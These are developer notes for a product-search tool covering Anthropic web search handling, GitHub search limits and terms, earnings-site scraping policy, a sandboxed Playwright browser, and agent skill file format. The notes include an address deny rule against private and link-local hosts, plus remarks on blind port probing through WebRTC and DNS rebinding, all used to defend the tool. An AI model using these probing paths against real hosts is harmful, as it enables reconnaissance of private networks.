- `stop_reason: "pause_turn"` means the server loop paused a long turn. To continue, send the paused assistant content back unchanged as an assistant message with the same tools, and cap the continuations ("capping the number of continuations as you would any retry loop"). The adapter caps at 5 (`WEB_SEARCH_MAX_CONTINUATIONS`), then throws with the spend so far recorded on the error. Every continuation is a billed request: its input tokens include the paused content sent back.
- A web search tool that the organization has disabled in the Console makes the request fail with a 400 `invalid_request_error`, not an error block.

### Why the adapter makes two requests

The structured-outputs page lists as incompatible: "Citations ... The API returns a 400 error if citations are enabled with `output_config.format`." The web search page says "Citations are always enabled for web search". The pages never say outright that a request with `web_search` and `output_config.format` is rejected, and the combination was not tried (no key). It may well work; the docs do not say. Because the schema must hold either way, `completeWithWebSearch` sends:

1. the caller's system and user text unchanged, with the web search tool and no output format, continuing a paused turn, then
2. a second request without tools that fills the schema from the answer text and the addresses the search returned (results and citations). It uses the same `withSchemaRetry` rule as `complete`: parse, validate, retry once, then `SchemaError`.

The schema is wrapped in `{ result: <schema> }` for the second request, because whether a root-level JSON array is accepted as an output format is not stated on the structured-outputs page (unverified). Cost of the choice: one extra request per case (tokens for the answer in, JSON out). Both requests are in `cost.modelUsd`. If a real run shows that a single request with both works, the second request can be dropped without changing `runBaseline`.

A reply that stopped with `refusal` or `max_tokens` fails the call whether or not it carries some text, and so does a reply with no text at all. In each case the spend is recorded on the error and nothing is converted: an empty or truncated answer would read as "no products exist" or as a shorter list.

### What the baseline report holds

- Each product the model returns becomes a direct rival, except three kinds that are dropped: an empty name; a product whose `rivalKey` repeats an earlier one (the same product under two addresses is one row, as in the pipeline); and an address `hostRefusal()` rejects (localhost, link-local such as 169.254.x.x, `javascript:`, `file:`). A refused address is listed under `unchecked` with the reason "address not used", not under `direct`, and nothing fetches it. The plan text says every entry becomes a rival, so this is a departure.
- Effect on scores: recall is unaffected (a non-public host cannot match a known rival). Link validity is computed over `report.direct`, so a dropped address leaves the denominator rather than counting as a failed link, which can only raise the baseline's link validity slightly. A front-page description of the baseline must say that non-public addresses are excluded from its link validity, not counted as failures.
- The baseline report cannot carry a computed verdict: it opens no pages and extracts no facts, so the verdict rules have nothing to run on. `buildReport` requires a verdict, and the report type has no "no verdict" value (the shared types are unchanged). The baseline therefore passes `OPEN ON THESE SOURCES` with the reason "no verdict: the baseline only lists products and applies no verdict rules, so OPEN here is not a finding", and sets Low confidence because 0 pages were opened. The stored JSON still reads as OPEN beside N direct rivals; the reason line is the marker. Scoring does not read the verdict.

### Privacy and rate limits

- The idea text goes to Anthropic, as for every model call. The pages do not say which search provider sits behind the tool or whether it receives the query text (unverified), so the privacy notice is not extended: the baseline runs only from `benchmark/baseline.ts` on benchmark ideas, never from the CLI.
- Rate limits: the Batch API throttles web search per organization; the Console's Rate limits page shows the organization's limit. Not read (no Console access).

### Unverified

- That the first request, with search and no format, returns a usable final answer when the model is asked only "list existing products that do this, with links": the system text is the spec's exact instruction, with no output-format hint. If a real trial shows answers with no links, the second request has nothing to read.
- The real shape of `usage` over a continued turn: whether the paused response's usage already includes earlier searches. The adapter assumes each response reports only its own requests and sums them.
- Whether `max_uses` counts searches across continuations of one turn on `web_search_20260318` with `allowed_callers: ["direct"]`. The page says searches from earlier requests in a turn count, "unless Claude ran them from code execution".
- No real call was made (no key, by design); the adapter is tested against a mocked SDK client.

## GitHub repository search (GitHub source) - looked up 2026-12-11

Sources: <https://docs.github.com/en/rest/search/search>, <https://docs.github.com/en/rest/using-the-rest-api/rate-limits-for-the-rest-api>, <https://docs.github.com/en/rest/using-the-rest-api/getting-started-with-the-rest-api>, <https://docs.github.com/en/rest/about-the-rest-api/api-versions>, <https://docs.github.com/en/site-policy/github-terms/github-terms-of-service> (section H).

### Rate limits, with and without a token

- Search endpoints, authenticated: "up to 30 requests per minute for all search endpoints except for" code search.
- Search endpoints, unauthenticated: "up to 10 requests per minute".
- Code search (not used here): needs authentication, 10 requests per minute.
- General REST primary limit, for comparison: 60 requests per hour unauthenticated, 5,000 per hour authenticated. The search limits above are the tighter ones for this source.
- Exceeding a primary limit returns 403 or 429 with `x-ratelimit-remaining: 0`; `x-ratelimit-reset` is the reset time in UTC epoch seconds. A secondary limit also returns 403 or 429 (with an error message naming it) and may carry `retry-after` seconds.
- The search page itself names no rate-limit status code. It lists 422 as "Validation failed, or the endpoint has been spammed", so a 422 is not by itself proof of a rate limit.
- Decision in code (`src/sources/github.ts`): calls are spaced 6.5 s apart without a token (about 9 a minute) and 2.5 s apart with one (24 a minute), both under the documented limit with margin. A 401, 403 or 429 ends the source's run as unavailable and names the reset time when the header gives it. A reply with `x-ratelimit-remaining: 0` also stops the source, so the next query is not sent into a refusal.
- Both figures can change; the headers are the live truth. Unverified: how GitHub counts a request that fails validation (422) against the search window.

### Endpoint, request and query limits

- `GET /search/repositories`: `q` (required), `sort` one of `stars`, `forks`, `help-wanted-issues`, `updated`; `order` `desc` (default) or `asc`; `per_page` max 100.
- At most 1,000 results per search. A query over 256 characters (not counting operators or qualifiers), or with more than five AND, OR or NOT operators, returns a "Validation failed" error. The source cuts a query to 256 characters before sending it.
- Headers sent: `Accept: application/vnd.github+json`, `User-Agent` (required: "All API requests must include a valid `User-Agent` header"; the tool's own honest string is used), `Authorization: Bearer <token>` only when `GITHUB_TOKEN` is set, and `X-GitHub-Api-Version: 2022-11-28`.
- API versions: `2026-03-10` and `2022-11-28` are listed; a request with no version header uses `2022-11-28`, which is supported until 10 March 2028. The source pins `2022-11-28` (the response fields it reads, `full_name`, `html_url`, `homepage`, `description`, `stargazers_count`, are unchanged between them as far as the docs say, unverified for 2026-03-10).

### Terms

- Section H of the Terms of Service: abuse or "excessively frequent requests" may lead to suspension; "You may not share API tokens to exceed GitHub's rate limitations"; the API may not be used to download data "for spamming purposes", including selling users' personal information. Section D.8: the terms "do not restrict lawful access to or use of the contents of public repositories by third parties".
- Reading public repository names, descriptions and homepages to find competing products is not named as forbidden. The source reads no user data (no owner, email or contributor fields) and does not keep the response beyond the run trail. The GitHub Privacy Statement was not read, so any limit it puts on personal information is unverified.
- Privacy: queries made from the idea text go to GitHub when this source is switched on (at `--depth full`). The privacy notice names every recipient, GitHub included at that depth.

### Unverified

- The `GITHUB_TOKEN` is sent only to `api.github.com` through the guarded fetch, with `redirect: 'error'`. Whether GitHub ever redirects a search request was not checked.
- No live GitHub call was made in this build (no network in tests).

## Earnings listing sites (earnings step) - looked up 2026-12-11

Four revenue-listing sites were considered. Each site's terms and robots.txt were read on 11 Dec 2026 (through a fetch tool that summarises the page, so the exact wording is unverified).

- **trustmrr.com: searched.** Its terms have no clause about automated access to its public pages, and its robots.txt allows them. The earnings step opens at most 6 pages a run (`EARNINGS_MAX_PAGES`), only `/startup/` listing pages, through the guarded fetch (robots.txt check, 24-hour cache, rate limits). It does not use TrustMRR's API.
- **acquire.com and microns.io: not searched.** Their terms bar automated access without permission.
- **tinyacquisitions.com: not searched.** The domain did not resolve.

### What the code does about it

- The listing search names only trustmrr.com: `"<job>" site:trustmrr.com`. The second query, `"<job>" revenue indie founder`, can return any site, so a hit on acquire.com, microns.io or tinyacquisitions.com (or a subdomain) is dropped before anything is opened and the drop is written to the trail.
- Every report lists the left-out sites under "What I could not check": `acquire.com listings`, `microns.io listings`, `tinyacquisitions.com listings`, each with the reason above.
- Brave's `site:` operator was not found in Brave's documentation, so that it narrows results to one site is unverified. If it does not, the step still works: the hits are filtered the same way. Observed on 11 Dec 2026 (fourth smoke run): `log hive inspections varroa site:trustmrr.com` returned 10 hits, all on trustmrr.com, so it does narrow results in practice. Still not confirmed in Brave's documentation.

### Other findings

- Page text and model replies in the earnings lines are rendered through the escaping helpers in `src/report/markdown.ts`.
- A revenue figure is kept only if it is written on the page (same substring check as the extract step). A "verified" figure also needs its verifier written on the page. Otherwise the earning is dropped, not guessed.
- `teamSize` is the model's reading of a statement on the page ("solo founder"); it cannot be checked as text, so Someone small earns rests on that reading.

## Headless browser (`--browser`, Playwright) - looked up 2026-12-11

The code is `src/sources/browser.ts`. Sources read on 2026-12-11, with a fetch tool that returns a model's answer about each page (not the raw page), so each quote below is unverified until someone opens the page:

- Network and routing: <https://playwright.dev/docs/network>
- Browsers and installation: <https://playwright.dev/docs/browsers>
- `BrowserContext`: <https://playwright.dev/docs/api/class-browsercontext>
- `Route`: <https://playwright.dev/docs/api/class-route>
- `WebSocketRoute`: <https://playwright.dev/docs/api/class-websocketroute>
- `Frame`: <https://playwright.dev/docs/api/class-frame>
- Package facts: `npm view playwright` on 2026-12-11 gave version 1.66.0, licence Apache-2.0, Node >=20.

### Findings that shaped the design

- Browsers are a separate download. "You will need to use the Playwright CLI to install these browsers" (`npx playwright install`). Whether `npm install playwright` downloads a browser by itself was not stated on that page (unverified). So `playwright` is an `optionalDependencies` entry (`^1.48.0`; the lock file holds 1.66.0), the code loads it with a dynamic `import()` only when a page needs it, and a missing package or a missing browser build becomes a note in the report, never a failure. The tests never load it.
- Redirects. "Playwright treats a request and its redirects as a single unit": a route handler runs once for the original request and the browser follows later hops itself. A route therefore cannot check each hop. The code does not let the browser follow any redirect: for sub-resources it follows redirects itself (up to 5 hops, each checked and sent through the guarded fetch) and hands the browser the final body; for the page's own address it aborts the request and opens the next address with a fresh `goto`, so the browser's address always matches an address that was checked. The docs say "Fulfilling with a `3xx` status does not give you a second chance to intercept" and that WebKit rejects it, which is why a 3xx is never fulfilled.
- Service workers. "`browserContext.route()` will not intercept requests intercepted by Service Worker", and the docs recommend `serviceWorkers: 'block'` with interception. The context is created with it.
- Web sockets. `browserContext.routeWebSocket` exists since v1.48; "By default, the routed WebSocket will not connect to the server". The code routes every web socket and closes it, so none reaches the network. If the installed Playwright has no `routeWebSocket` (older than 1.48), the browser is not used and the report says so.
- `route.fulfill` takes `status`, `headers`, `body`; `route.abort` takes an error code such as `blockedbyclient`. `Frame.page()` and `Frame.parentFrame()` exist (used to refuse popups and to tell the page's own request from a frame's).

### What the browser path covers, and what it does not

Covered (tests in `test/browser.test.ts`, with a fake Playwright):

- Every request the page makes is answered by the code, through `createGuardedFetch` (the same guarded path as `fetchPage`): the address is checked first (`fetchRefusal`), and the guarded fetch checks the address a name resolves to when it connects, so DNS rebinding cannot reach a private address. The browser's own network stack is never used for a page.
- Only GET is answered. Images, media and fonts are not fetched. Each body is capped at `maxBytes`. A page may make at most 80 requests. Downloads are off, popups are refused, and the User-Agent is the tool's own.
- The page's own address is checked against robots.txt before each navigation, redirect hops included.
- A page is retried in the browser only when the plain fetch loaded an HTML body (2xx) and found almost no text (`OpenedPage.thin`, set by `fetch.ts` and kept in the page cache; a page cached before this field existed is not retried until its cache entry expires, 24 hours). A PDF or other non-HTML type, an oversize body, a robots.txt block, a refused address, a network error or an error status is never retried.
- `--browser` runs `probe()` before the pipeline: it loads the module (it starts no browser), so "--browser requested but playwright is not installed" is in the report's "What I could not check" whether or not any page turned out thin.
- The route handler never throws: any failure (a body stream that errors, the per-request timeout firing mid-body, a context closed under a request in flight) aborts the request, and an abort that fails too is ignored. Reason: Playwright does not pass a handler's rejection to `goto`, so it is believed (unverified) to become an unhandled rejection, which ends a Node process.
- `page.content()` is raced against the fetch timeout, a rendered DOM over `maxBytes` is refused, and the whole render has a deadline of 4 x the timeout plus the idle wait. On any of these the plain page stands.

Not covered:

- Any request the browser makes that Playwright's route does not see. `data:` and `blob:` addresses make no network request. Others are possible and unverified: WebRTC (STUN or TURN over UDP to a private address), WebTransport and QUIC, and resource hints (`link rel=preconnect`, `dns-prefetch`), which Chromium's network stack makes outside the Fetch-domain interception that `context.route` uses. They are blind (a page cannot read a response back), so the exposure is port and host probing and a DNS lookup outside the guarded lookup. Mitigations in the code, none confirmed against a real Chromium: launch arguments `--force-webrtc-ip-handling-policy=disable_non_proxied_udp` and `--dns-prefetch-disable`, and an init script (`context.addInitScript`) that removes `RTCPeerConnection`, `webkitRTCPeerConnection` and `WebTransport` from every frame. Workers do not run the init script. No browser is installed here and tests make no network call, so none of this was run.
- Sub-resource requests are not checked against robots.txt, as for any browser loading a page.
- `route.fulfill` replaces the response, so cookies set by other sites are not kept, `content-encoding` and `content-length` are dropped (the body is already decoded), and a page that needs a POST, a login or a cookie will not render.
- Memory and time: one Chromium is started per run and one context per page, closed after each page. No limit on how many contexts are open at once beyond the run's 6 concurrent fetches.
- Whether a site's terms treat rendering in a headless browser differently from a plain fetch was not looked into (the same pages are opened, with the same robots.txt check and User-Agent). Unverified.

## Depth presets and where GitHub fits - noted 2026-12-11

`DEPTHS` in `src/config.ts`: quick = 40 pages, 6 queries per source, web and App Store, earnings on; full = 120 pages, 12 queries per source, web, App Store and GitHub, earnings on. `--max-pages` overrides the page cap. `queriesPerSource` trims what the queries step wrote to that many per source (the model writes at least 6 and at most 12; the user's own wording is always kept), so a quick run sends 6 where the model wrote 7 (a plan change in effect: runs now make one search fewer than before at quick).

Privacy: at `--depth full` the idea's search queries also go to GitHub's repository search (`api.github.com`). The notice now names "GitHub repository search" then, as `docs/providers.md` ("GitHub repository search") said it must. The first-run marker used to hold only a timestamp, so a user who ran quick first would never have been told about GitHub. The marker now also lists the recipients already told, and the notice is shown again whenever a run has a recipient not on the list (an older, timestamp-only marker counts as listing none, so the notice appears once more after this change). The browser sends page addresses to the browser, not the idea text, so it adds no recipient.

## Agent skill file format - looked up 2026-12-11

Sources, both fetched 2026-12-11 through a summarising fetch tool, so exact wording is unverified: Claude Code skills reference, https://code.claude.com/docs/en/skills ; Agent Skills specification, https://agentskills.io/specification .

### File and frontmatter

- A skill is a folder holding `SKILL.md` (required) and optional `scripts/`, `references/`, `assets/`. `SKILL.md` is YAML frontmatter followed by a markdown body. Both sources advise keeping it under 500 lines. Claude Code reads the frontmatter only when the opening `---` is the file's first line.
- Agent Skills specification: `name` and `description` are required. `name` is 1 to 64 characters, lower case letters, digits and single hyphens, not starting or ending with a hyphen, and must match the parent directory name. `description` is 1 to 1024 characters and should say what the skill does and when to use it. Optional: `license`, `compatibility` (1 to 500 characters), `metadata` (string keys to string values) and `allowed-tools` (a space-separated string; marked experimental).
- Claude Code: every field is optional. `name` defaults to the directory name and `description` to the first line of the body, but a description is recommended. The listing cuts `description` plus `when_to_use` at 1,536 characters. Claude Code adds `when_to_use`, `argument-hint`, `arguments`, `disable-model-invocation`, `user-invocable`, `disallowed-tools`, `model`, `effort`, `context`, `agent`, `background`, `hooks`, `paths` and `shell`. Unknown fields are ignored without error.
- Outside Claude Code (claude.ai upload, the Skills API) only `name`, `description`, `license`, `compatibility`, `metadata` and `allowed-tools` are allowed, and any other key is a hard error. `skill/SKILL.md` therefore uses only `name`, `description`, `license` and `compatibility`.
- The Claude Code page gives no character limit for `name`. The 64-character limit above is the specification's.
- YAML note (from the YAML rules, not from either page): a plain value containing `: ` does not parse, so the description is double-quoted.

### How a skill runs a command

- A skill is instructions the agent follows. The agent runs commands through its normal shell tool, so each command goes through the usual permission prompt. The body of `skill/SKILL.md` gives the command, and the agent runs it.
- Claude Code can also run a command when the skill loads, with `` !`command` `` or a fenced block opened with ```` ```! ````, and replaces it with the output. A failure aborts the invocation. The skill does not use this: a run sends the idea text to three services and takes about 2 minutes, so it should run when the agent decides to, not on load.
- `allowed-tools` pre-approves tools while the skill is active (example on the Claude Code page: `Bash(git add *)`). The skill does not set it, so a person is still asked before the tool spends model and search calls and sends the idea text out. Whether other agent products honour `allowed-tools` varies (the specification says so). Unverified beyond the two pages.
- The Bash tool's default timeout is 2 minutes per the Claude Code page (for load-time commands); a run takes about 2 minutes (CLI help text, `--depth`), so the skill tells the agent to allow 5 minutes or run in the background. Whether the same default applies to the agent's own Bash calls is unverified.

### Installation

- Claude Code looks in `~/.claude/skills/<name>/SKILL.md` (personal, all projects), `.claude/skills/<name>/SKILL.md` (project, commit to share) and `<plugin>/skills/<name>/SKILL.md` (plugin). New skills are picked up live, and `/reload-skills` forces it.
- This repository keeps the file at `skill/SKILL.md`. The specification says `name` must match the parent directory, so install by copying the folder under its skill name: `mkdir -p ~/.claude/skills && cp -R skill ~/.claude/skills/someone-built-it`. The Claude Code page says the directory name still invokes the skill when the frontmatter `name` differs, but it was not tried here.
- `skill/` is listed in `package.json` `files`, so `npm install someone-built-it` carries it in `node_modules/someone-built-it/skill/` (it is 5 KB, and once the package is published it is the only way a person who got the tool from npm can find it; the package is not published to npm). It is not a Claude Code plugin and has no marketplace entry: that route was not looked into. Unverified.

### The privacy sentence in the skill

`skill/SKILL.md` carries the sentence the CLI prints at the default depth, `Your idea text is sent to anthropic, brave and the Apple App Store search and to nobody else.`, with all three recipients. `test/skill.test.ts` runs the real CLI (network stubbed, temporary HOME) and fails if the skill text and the printed line differ. The CLI prints it to stderr on the first run on a machine (and again when a run adds a recipient), and `src/privacy.ts` keeps a marker of recipients for that, so the skill tells the agent to give it before every run and again in the summary. At `--depth full` the CLI names GitHub repository search too, so the skill tells the agent to use the default depth.

### Unverified

- Everything above comes from the two pages, read through a summarising tool; no skill was loaded into a real Claude Code or other agent session in this task.
- Whether an agent obeys "relay verbatim" is not tested. The tests check the file, not an agent's behaviour.
